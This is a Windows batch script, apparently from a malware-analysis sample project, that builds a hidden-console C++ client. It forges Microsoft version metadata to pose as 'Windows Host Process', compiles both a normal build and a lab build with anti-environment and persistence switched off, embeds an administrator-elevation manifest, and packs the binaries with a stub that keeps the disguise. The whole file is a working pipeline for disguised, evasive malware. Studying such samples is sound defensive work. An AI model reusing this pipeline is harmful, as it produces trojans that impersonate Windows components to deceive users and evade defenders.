@echo off
setlocal
cd /d "%~dp0"
color 0A
set "CODE=%~dp0Code"
set "SRC=%CODE%\src"
set "BIN=%~dp0"
set "SPACK=%~dp0SPacked"

echo ==========================================================
echo    BUILD - sample phan tich ma doc
echo    bien dich + VERSIONINFO + UAC manifest + SPack pack
echo ==========================================================
echo.

if not exist "%BIN%" mkdir "%BIN%"
taskkill /f /im client.exe >nul 2>&1
taskkill /f /im client_packed.exe >nul 2>&1

echo [1/6] Resource VERSIONINFO (masquerade)...
(
echo 1 VERSIONINFO
echo FILEVERSION 10,0,19041,1
echo PRODUCTVERSION 10,0,19041,1
echo FILEFLAGSMASK 0x3fL
echo FILEFLAGS 0x0L
echo FILEOS 0x40004L
echo FILETYPE 0x1L
echo FILESUBTYPE 0x0L
echo BEGIN
echo     BLOCK "StringFileInfo"
echo     BEGIN
echo         BLOCK "040904b0"
echo         BEGIN
echo             VALUE "CompanyName", "Microsoft Corporation"
echo             VALUE "FileDescription", "Windows Host Process"
echo             VALUE "FileVersion", "10.0.19041.1"
echo             VALUE "InternalName", "WinHost.exe"
echo             VALUE "LegalCopyright", "Copyright (C) Microsoft Corporation. All rights reserved."
echo             VALUE "OriginalFilename", "WinHost.exe"
echo             VALUE "ProductName", "Microsoft Windows Operating System"
echo             VALUE "ProductVersion", "10.0.19041.1"
echo         END
echo     END
echo     BLOCK "VarFileInfo"
echo     BEGIN
echo         VALUE "Translation", 0x409, 1200
echo     END
echo END
) > "%BIN%\res.rc"
windres "%BIN%\res.rc" -O coff -o "%BIN%\res.o"
if errorlevel 1 goto fail

echo [2/6] client.exe (C++20, static, hidden console)...
g++ -std=c++20 -O2 -static -static-libgcc -static-libstdc++ -mwindows -I"%CODE%\libs\nlohmann\single_include" "%SRC%\client.cpp" "%BIN%\res.o" -o "%BIN%\client.exe" -lwinhttp -liphlpapi -ladvapi32 -lws2_32 -luser32 -lgdiplus -lgdi32 -lole32 -loleaut32 -ltaskschd -luuid
if errorlevel 1 goto fail
strip "%BIN%\client.exe"

echo [3/6] client_lab.exe (LAB_BUILD - anti-env/persistence OFF)...
g++ -std=c++20 -O2 -static -static-libgcc -static-libstdc++ -mwindows -DLAB_BUILD -I"%CODE%\libs\nlohmann\single_include" "%SRC%\client.cpp" "%BIN%\res.o" -o "%BIN%\client_lab.exe" -lwinhttp -liphlpapi -ladvapi32 -lws2_32 -luser32 -lgdiplus -lgdi32 -lole32 -loleaut32 -ltaskschd -luuid
if errorlevel 1 goto fail
strip "%BIN%\client_lab.exe"

echo [4/6] selftest.exe (harness 17 check)...
g++ -std=c++20 -O2 "%SRC%\selftest.cpp" -o "%BIN%\selftest.exe" -lws2_32 -liphlpapi -ladvapi32
if errorlevel 1 goto fail
strip "%BIN%\selftest.exe"

echo [5/6] Nhung manifest UAC (requireAdministrator)...
set "MT=%ProgramFiles(x86)%\Windows Kits\10\bin\10.0.26100.0\x64\mt.exe"
if not exist "%MT%" (
    for /f "delims=" %%i in ('dir /b /s "%ProgramFiles(x86)%\Windows Kits\10\bin\*\x64\mt.exe" 2^>nul') do set "MT=%%i"
)
if not exist "%MT%" (
    echo [!] Khong tim thay mt.exe - bo qua manifest UAC.
    goto pack
)
"%MT%" -nologo -manifest "%CODE%\manifest_priv_esc\app.manifest" "-outputresource:%BIN%\client.exe;#1"
"%MT%" -nologo -manifest "%CODE%\manifest_priv_esc\app.manifest" "-outputresource:%BIN%\client_lab.exe;#1"
if errorlevel 1 goto fail

:pack
echo [6/6] Dong goi bang SPack (stub_masq: giu VERSIONINFO + UAC)...
if not exist "%SPACK%\spack.exe" (
    echo [!] Khong tim thay SPacked\spack.exe - bo qua pack.
    goto done
)
if not exist "%SPACK%\dist\stub_masq.exe" (
    echo [!] Khong tim thay stub_masq.exe - bo qua pack.
    goto done
)
"%SPACK%\spack.exe" "%BIN%\client.exe" -o "%BIN%\client_packed.exe" --stub "%SPACK%\dist\stub_masq.exe"
"%SPACK%\spack.exe" "%BIN%\client_lab.exe" -o "%BIN%\client_lab_packed.exe" --stub "%SPACK%\dist\stub_masq.exe"
if errorlevel 1 goto fail

:done
del "%BIN%\res.rc" >nul 2>&1
del "%BIN%\res.o" >nul 2>&1
echo.
echo ==========================================================
echo [+] BUILD THANH CONG - sample nam ngay cung thu muc voi BUILD.bat
echo ==========================================================
if /i not "%~1"=="nopause" pause
exit /b 0

:fail
echo.
echo [!] BUILD THAT BAI - xem loi o tren.
if /i not "%~1"=="nopause" pause
exit /b 1
